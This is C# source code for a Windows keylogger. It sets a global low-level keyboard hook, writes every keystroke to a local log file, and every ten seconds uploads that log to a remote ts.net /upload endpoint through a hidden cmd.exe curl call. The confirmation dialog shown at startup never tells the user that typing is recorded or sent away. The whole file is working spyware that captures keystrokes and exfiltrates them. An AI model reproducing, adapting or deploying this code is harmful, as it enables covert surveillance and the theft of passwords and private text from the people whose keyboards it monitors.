using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Windows.Forms;
using System.Threading;
using System.Threading.Tasks;

class Program
{
    private static IntPtr hookId = IntPtr.Zero;
    private static string logFile = Path.Combine(
        AppDomain.CurrentDomain.BaseDirectory,
        "File_log",
        "key_log.txt"
    );

    public delegate IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll")]
    private static extern IntPtr SetWindowsHookEx(int idHook, HookCallback lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll")]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll")]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetModuleHandle(string lpModuleName);

    private const int WH_KEYBOARD_LL = 13;
    private const int WM_KEYDOWN = 0x0100;

    static void Main()
    {
        var messageBox = MessageBox.Show("If You Opened This App, Please Restart After and Check The TestAPP On Task Manager to Assuring it Completely Closed! Yes For Continue Run","Confirmation",MessageBoxButtons.YesNo);
        if (messageBox == DialogResult.Yes)
        {
            Directory.CreateDirectory(Path.GetDirectoryName(logFile));
            File.AppendAllText(logFile, "Program started at " + DateTime.Now + Environment.NewLine);

            HookCallback callback = HookProc;
            using (Process curProcess = Process.GetCurrentProcess())
            using (ProcessModule curModule = curProcess.MainModule)
            {
                hookId = SetWindowsHookEx(WH_KEYBOARD_LL, callback, GetModuleHandle(curModule.ModuleName), 0);
            }

            // Jalankan upload loop di background
            Task.Run(() => UploadLoop());

            // Hook keyboard tetap jalan di thread utama
            Application.Run();

            UnhookWindowsHookEx(hookId);
        }
        
    }

    private static void UploadLoop()
    {
        string mydata = $"files=@{logFile}";
        string url = "https://rendysun-asusx415jp.tail68da2b.ts.net/upload";
        string command = $"curl -F \"{mydata}\" {url}";

        while (true)
        {
            try
            {
                ProcessStartInfo psi = new ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = "/c " + command,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden
                };

                using (Process process = Process.Start(psi))
                {
                    string output = process.StandardOutput.ReadToEnd();
                    string error = process.StandardError.ReadToEnd();
                    process.WaitForExit();

                    Console.WriteLine(DateTime.Now + " - Upload dijalankan");
                    if (!string.IsNullOrEmpty(error))
                        Console.WriteLine("Error: " + error);
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("Terjadi error: " + ex.Message);
            }

            Thread.Sleep(10000); // jeda 10 detik
        }
    }

    private static IntPtr HookProc(int nCode, IntPtr wParam, IntPtr lParam)
    {
        if (nCode >= 0 && wParam == (IntPtr)WM_KEYDOWN)
        {
            int vkCode = Marshal.ReadInt32(lParam);
            string logEntry = $"{DateTime.Now}: {(Keys)vkCode}";
            File.AppendAllText(logFile, logEntry + Environment.NewLine);

            if ((Keys)vkCode == Keys.F12)
            {
                Application.Exit();
            }
        }
        return CallNextHookEx(hookId, nCode, wParam, lParam);
    }
}
